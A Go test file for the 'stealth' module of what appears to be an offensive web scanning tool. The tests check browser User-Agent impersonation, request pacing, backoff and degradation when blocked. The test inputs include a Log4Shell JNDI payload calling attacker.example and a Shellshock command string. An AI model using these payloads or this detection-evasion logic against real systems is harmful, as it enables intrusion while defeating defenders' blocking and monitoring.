package stealth

import (
	"net/http"
	"testing"
	"time"

	"github.com/Autumn-27/artex/internal/httpidentity"
)

type fakeClock struct {
	now    time.Time
	sleeps []time.Duration
}

func (f *fakeClock) Now() time.Time { return f.now }
func (f *fakeClock) Sleep(d time.Duration) {
	f.sleeps = append(f.sleeps, d)
	f.now = f.now.Add(d)
}

func newTestController(p Policy, c *fakeClock) *Controller {
	ctl := NewController(func() Policy { return p })
	ctl.now = c.Now
	ctl.sleep = c.Sleep
	return ctl
}

func testHeaders(ua string) http.Header {
	h := make(http.Header)
	if ua != "" {
		h.Set("User-Agent", ua)
	}
	h.Set("Cookie", "sid=abc")
	h.Set("X-Custom", "keep-me")
	h.Set("Content-Type", "application/json")
	return h
}

func TestApplyPresentationPreservesFrozenSurfaceAndIsDeterministic(t *testing.T) {
	base := testHeaders(httpidentity.DefaultUserAgent())
	base.Set("Accept-Language", "fr-FR,fr;q=0.9")
	beforeDigest := FrozenDigest(http.MethodPost, base)

	h1 := base.Clone()
	if !ApplyPresentation(h1, http.MethodPost, "sess-1|target.example") {
		t.Fatal("ApplyPresentation refused a known browser UA")
	}
	if h1.Get("User-Agent") == httpidentity.DefaultUserAgent() && len(httpidentity.KnownUserAgents()) > 1 {
		// The deterministic pick may equal the default for this seed; that is valid,
		// so just confirm it is a known sample.
		if !httpidentity.IsKnownUserAgent(h1.Get("User-Agent")) {
			t.Fatalf("rewritten UA is not a known sample: %q", h1.Get("User-Agent"))
		}
	}
	if FrozenDigest(http.MethodPost, h1) != beforeDigest {
		t.Fatal("frozen surface changed after presentation rewrite")
	}
	if h1.Get("Cookie") != "sid=abc" || h1.Get("X-Custom") != "keep-me" || h1.Get("Content-Type") != "application/json" {
		t.Fatalf("explicit headers were modified: %v", h1)
	}
	if h1.Get("Accept-Language") != "fr-FR,fr;q=0.9" {
		t.Fatalf("explicit Accept-Language was overwritten: %q", h1.Get("Accept-Language"))
	}

	h2 := base.Clone()
	ApplyPresentation(h2, http.MethodPost, "sess-1|target.example")
	if h1.Get("User-Agent") != h2.Get("User-Agent") {
		t.Fatalf("same seed produced different UA: %q vs %q", h1.Get("User-Agent"), h2.Get("User-Agent"))
	}

	seen := map[string]bool{}
	for i := 0; i < 64; i++ {
		h := base.Clone()
		ApplyPresentation(h, http.MethodGet, "seed-"+string(rune('a'+i%26))+"|host")
		seen[h.Get("User-Agent")] = true
	}
	if len(seen) < 2 {
		t.Fatal("seed hashing never varied the identity")
	}
}

func TestApplyPresentationFreezesCustomAndEmptyUserAgent(t *testing.T) {
	cases := []string{
		"${jndi:ldap://attacker.example/a}",
		"() { :;}; /bin/bash -c id",
		"Captured-UA/1.0",
		"",
	}
	for _, ua := range cases {
		h := make(http.Header)
		if ua != "" {
			h.Set("User-Agent", ua)
		} else {
			h.Set("User-Agent", "")
		}
		before := FrozenDigest(http.MethodGet, h)
		if ApplyPresentation(h, http.MethodGet, "seed|host") {
			t.Fatalf("custom/empty UA %q was rewritten to %q", ua, h.Get("User-Agent"))
		}
		if h.Get("User-Agent") != ua || FrozenDigest(http.MethodGet, h) != before {
			t.Fatalf("frozen request mutated for UA %q: %v", ua, h)
		}
	}
}

func TestApplyPresentationSyncsDerivedBrowserHeaders(t *testing.T) {
	oldUA := httpidentity.DefaultUserAgent()
	oldDerived := httpidentity.HeadersForUserAgent(oldUA, http.MethodGet)
	h := make(http.Header)
	h.Set("User-Agent", oldUA)
	for name, val := range oldDerived {
		// A real browser (Sec-Fetch-* present) keeps its own identity; emulate a
		// shim-injected script client that carries the curated UA without them.
		if name == "Sec-Fetch-Dest" || name == "Sec-Fetch-Mode" {
			continue
		}
		h.Set(name, val)
	}
	h.Set("X-Token", "secret")
	beforeFrozen := FrozenDigest(http.MethodGet, h)

	// Find a seed whose identity differs from the old UA.
	var newUA string
	for i := 0; i < 128; i++ {
		candidate := h.Clone()
		ApplyPresentation(candidate, http.MethodGet, "vary-"+string(rune('a'+i%26))+"|host")
		if candidate.Get("User-Agent") != oldUA {
			newUA = candidate.Get("User-Agent")
			h = candidate
			break
		}
	}
	if newUA == "" {
		t.Fatal("could not find a differing deterministic identity")
	}
	if h.Get("X-Token") != "secret" || FrozenDigest(http.MethodGet, h) != beforeFrozen {
		t.Fatal("frozen headers changed while syncing derived headers")
	}
	want := httpidentity.HeadersForUserAgent(newUA, http.MethodGet)
	for name, val := range want {
		if got := h.Get(name); got != val {
			t.Fatalf("%s = %q, want %q for UA %q", name, got, val, newUA)
		}
	}
	wantSet := map[string]bool{"User-Agent": true}
	for name := range want {
		wantSet[name] = true
	}
	for name, oldVal := range oldDerived {
		if wantSet[name] {
			continue
		}
		if got := h.Get(name); got == oldVal && got != "" {
			t.Fatalf("stale derived header %s=%q kept for new UA", name, got)
		}
	}
}

func TestApplyPresentationKeepsSelfConsistentBrowserIdentity(t *testing.T) {
	ua := httpidentity.DefaultUserAgent()
	derived := httpidentity.HeadersForUserAgent(ua, http.MethodGet)
	h := make(http.Header)
	h.Set("User-Agent", ua)
	for name, val := range derived {
		h.Set(name, val)
	}
	before := h.Clone()

	if ApplyPresentation(h, http.MethodGet, "any-seed|target.example") {
		t.Fatal("a real browser's own identity must not be rewritten")
	}
	if got := h.Get("User-Agent"); got != ua {
		t.Fatalf("browser User-Agent rewritten to %q", got)
	}
	for name, val := range derived {
		if got := h.Get(name); got != val {
			t.Fatalf("browser header %s changed: %q -> %q", name, val, got)
		}
	}
	if FrozenDigest(http.MethodGet, h) != FrozenDigest(http.MethodGet, before) {
		t.Fatal("frozen surface changed for a browser request")
	}
}

// An authenticated session must keep one identity for its whole lifetime: a
// mid-session UA rotation would invalidate the cookie/CSRF state the exploit
// depends on, and degradation must fall back to pacing instead of rotating.
func TestAuthenticatedSessionKeepsOneIdentity(t *testing.T) {
	clk := &fakeClock{now: time.Unix(1_700_000_000, 0)}
	ctl := newTestController(Policy{Enabled: true}, clk)
	const seed = "task-7|target.example"

	authHeaders := func() http.Header {
		h := testHeaders("curl/8.4.0")
		h.Set("Cookie", "session=abc; csrf=xyz")
		h.Set("Authorization", "Bearer token-1")
		return h
	}
	base := authHeaders()
	baseDigest := FrozenDigest(http.MethodGet, base)

	first := authHeaders()
	if r := ctl.BeforeRequest("target.example", http.MethodGet, seed, first, false); !r.Tracked || !r.Applied {
		t.Fatalf("first authenticated request = %+v, want tracked+applied", r)
	}
	wantUA := first.Get("User-Agent")
	if wantUA == "curl/8.4.0" {
		t.Fatalf("script UA was not rewritten: %q", wantUA)
	}

	for i := 0; i < 4; i++ {
		h := authHeaders()
		ctl.BeforeRequest("target.example", http.MethodGet, seed, h, false)
		ctl.ObserveResponse("target.example", seed, http.StatusOK)
		if got := h.Get("User-Agent"); got != wantUA {
			t.Fatalf("request %d rotated identity: %q -> %q", i, wantUA, got)
		}
		if h.Get("Cookie") != "session=abc; csrf=xyz" || h.Get("Authorization") != "Bearer token-1" {
			t.Fatalf("request %d mutated session headers: %v", i, h)
		}
	}

	for i := 0; i < degradeBlockThreshold; i++ {
		ctl.ObserveResponse("target.example", seed, http.StatusForbidden)
	}
	degraded := authHeaders()
	if r := ctl.BeforeRequest("target.example", http.MethodGet, seed, degraded, false); !r.Degraded || r.Applied {
		t.Fatalf("degraded request = %+v, want degraded without rewrite", r)
	}
	if degraded.Get("User-Agent") != "curl/8.4.0" {
		t.Fatalf("degraded request rewrote UA to %q", degraded.Get("User-Agent"))
	}

	clk.now = clk.now.Add(degradeWindow + time.Minute)
	recovered := authHeaders()
	ctl.BeforeRequest("target.example", http.MethodGet, seed, recovered, false)
	if got := recovered.Get("User-Agent"); got != wantUA {
		t.Fatalf("identity after recovery = %q, want %q (must not rotate)", got, wantUA)
	}
	if FrozenDigest(http.MethodGet, recovered) != baseDigest {
		t.Fatal("session headers changed across the session lifetime")
	}
}

func TestBeforeRequestPacingAndCriticalExemption(t *testing.T) {
	clk := &fakeClock{now: time.Unix(1_700_000_000, 0)}
	ctl := newTestController(Policy{Enabled: true, MinInterval: 100 * time.Millisecond}, clk)

	h := testHeaders(httpidentity.DefaultUserAgent())
	r1 := ctl.BeforeRequest("a.example", http.MethodGet, "s|a.example", h, false)
	if !r1.Tracked || r1.Waited != 0 {
		t.Fatalf("first request = %+v, want tracked without wait", r1)
	}
	r2 := ctl.BeforeRequest("a.example", http.MethodGet, "s|a.example", h, false)
	if r2.Waited != 100*time.Millisecond {
		t.Fatalf("second request waited %v, want 100ms", r2.Waited)
	}
	r3 := ctl.BeforeRequest("b.example", http.MethodGet, "s|b.example", h, false)
	if r3.Waited != 0 {
		t.Fatalf("different host waited %v, want 0", r3.Waited)
	}

	before := clk.now
	exempt := testHeaders("${jndi:ldap://x/a}")
	critical := exempt.Clone()
	critical.Set(CriticalHeader, "1")
	r4 := ctl.BeforeRequest("a.example", http.MethodGet, "s|a.example", critical, true)
	if r4.Tracked || r4.Applied || r4.Waited != 0 || !clk.now.Equal(before) {
		t.Fatalf("critical request = %+v, clock moved=%v", r4, clk.now.Sub(before))
	}
	if critical.Get("User-Agent") != "${jndi:ldap://x/a}" {
		t.Fatalf("critical request UA mutated: %q", critical.Get("User-Agent"))
	}

	asset := testHeaders(httpidentity.DefaultUserAgent())
	asset.Set("Sec-Fetch-Dest", "script")
	if r := ctl.BeforeRequest("c.example", http.MethodGet, "s|c.example", asset, false); r.Waited != 0 {
		t.Fatalf("browser subresource was paced: %v", r.Waited)
	}
	if r := ctl.BeforeRequest("c.example", http.MethodGet, "s|c.example", asset.Clone(), false); r.Waited != 0 {
		t.Fatalf("browser subresource burst was paced: %v", r.Waited)
	}
}

func TestObserveResponseBackoffAndDegrade(t *testing.T) {
	clk := &fakeClock{now: time.Unix(1_700_000_000, 0)}
	ctl := newTestController(Policy{Enabled: true}, clk)

	if obs := ctl.ObserveResponse("a.example", "s|a.example", http.StatusTooManyRequests); obs.Backoff != 2*time.Second || obs.Degraded {
		t.Fatalf("first 429 = %+v", obs)
	}
	h := testHeaders(httpidentity.DefaultUserAgent())
	if r := ctl.BeforeRequest("a.example", http.MethodGet, "s|a.example", h, false); r.Waited != 2*time.Second {
		t.Fatalf("backoff wait = %v, want 2s", r.Waited)
	}
	ctl.ObserveResponse("a.example", "s|a.example", http.StatusTooManyRequests)
	if obs := ctl.ObserveResponse("a.example", "s|a.example", http.StatusServiceUnavailable); !obs.Degraded {
		t.Fatalf("third blocked response did not degrade: %+v", obs)
	}
	h = testHeaders(httpidentity.DefaultUserAgent())
	beforeUA := h.Get("User-Agent")
	r := ctl.BeforeRequest("a.example", http.MethodGet, "s|a.example", h, false)
	if !r.Degraded || r.Applied || h.Get("User-Agent") != beforeUA {
		t.Fatalf("degraded request = %+v, UA changed to %q", r, h.Get("User-Agent"))
	}
	clk.now = clk.now.Add(degradeWindow + time.Minute)
	r = ctl.BeforeRequest("a.example", http.MethodGet, "s|a.example", h, false)
	if r.Degraded {
		t.Fatalf("host stayed degraded after window: %+v", r)
	}

	// 2xx clears consecutive failures.
	for i := 0; i < 2; i++ {
		ctl.ObserveResponse("b.example", "s|b.example", http.StatusForbidden)
	}
	ctl.ObserveResponse("b.example", "s|b.example", http.StatusOK)
	if obs := ctl.ObserveResponse("b.example", "s|b.example", http.StatusForbidden); obs.Degraded {
		t.Fatalf("success did not reset failure count: %+v", obs)
	}
}

func TestStateIsolatedPerSeed(t *testing.T) {
	clk := &fakeClock{now: time.Unix(1_700_000_000, 0)}
	ctl := newTestController(Policy{Enabled: true, MinInterval: 100 * time.Millisecond}, clk)

	h := testHeaders(httpidentity.DefaultUserAgent())
	ctl.BeforeRequest("a.example", http.MethodGet, "seed-a|a.example", h, false)
	if r := ctl.BeforeRequest("a.example", http.MethodGet, "seed-b|a.example", h.Clone(), false); r.Waited != 0 {
		t.Fatalf("different seed was paced by another identity: %v", r.Waited)
	}
	for i := 0; i < degradeBlockThreshold; i++ {
		ctl.ObserveResponse("a.example", "seed-a|a.example", http.StatusForbidden)
	}
	if r := ctl.BeforeRequest("a.example", http.MethodGet, "seed-a|a.example", testHeaders(httpidentity.DefaultUserAgent()), false); !r.Degraded {
		t.Fatalf("seed-a should be degraded: %+v", r)
	}
	if r := ctl.BeforeRequest("a.example", http.MethodGet, "seed-b|a.example", testHeaders(httpidentity.DefaultUserAgent()), false); r.Degraded {
		t.Fatalf("seed-b degraded by seed-a's pressure: %+v", r)
	}
}

func TestDisabledPolicyAndTakeCritical(t *testing.T) {
	clk := &fakeClock{now: time.Unix(1_700_000_000, 0)}
	ctl := newTestController(Policy{Enabled: false, MinInterval: time.Second}, clk)
	h := testHeaders(httpidentity.DefaultUserAgent())
	beforeUA := h.Get("User-Agent")
	if r := ctl.BeforeRequest("a.example", http.MethodGet, "s", h, false); r.Tracked || r.Applied || r.Waited != 0 {
		t.Fatalf("disabled policy acted: %+v", r)
	}
	if h.Get("User-Agent") != beforeUA {
		t.Fatal("disabled policy rewrote headers")
	}
	if obs := ctl.ObserveResponse("a.example", "", http.StatusTooManyRequests); obs != (Observation{}) {
		t.Fatalf("disabled policy observed response: %+v", obs)
	}

	hd := http.Header{"X-Artex-Critical": {"1"}}
	if !TakeCritical(hd) {
		t.Fatal("TakeCritical missed marker")
	}
	if hd.Get(CriticalHeader) != "" {
		t.Fatal("TakeCritical left marker behind")
	}
	lower := http.Header{"x-artex-critical": {"1"}}
	if !TakeCritical(lower) {
		t.Fatal("TakeCritical missed lowercase marker")
	}
	if _, left := lower["x-artex-critical"]; left {
		t.Fatal("TakeCritical left lowercase marker behind")
	}
	off := http.Header{"X-Artex-Critical": {"0"}}
	if TakeCritical(off) || off.Get(CriticalHeader) != "" {
		t.Fatal("TakeCritical(0) should strip but not exempt")
	}
}
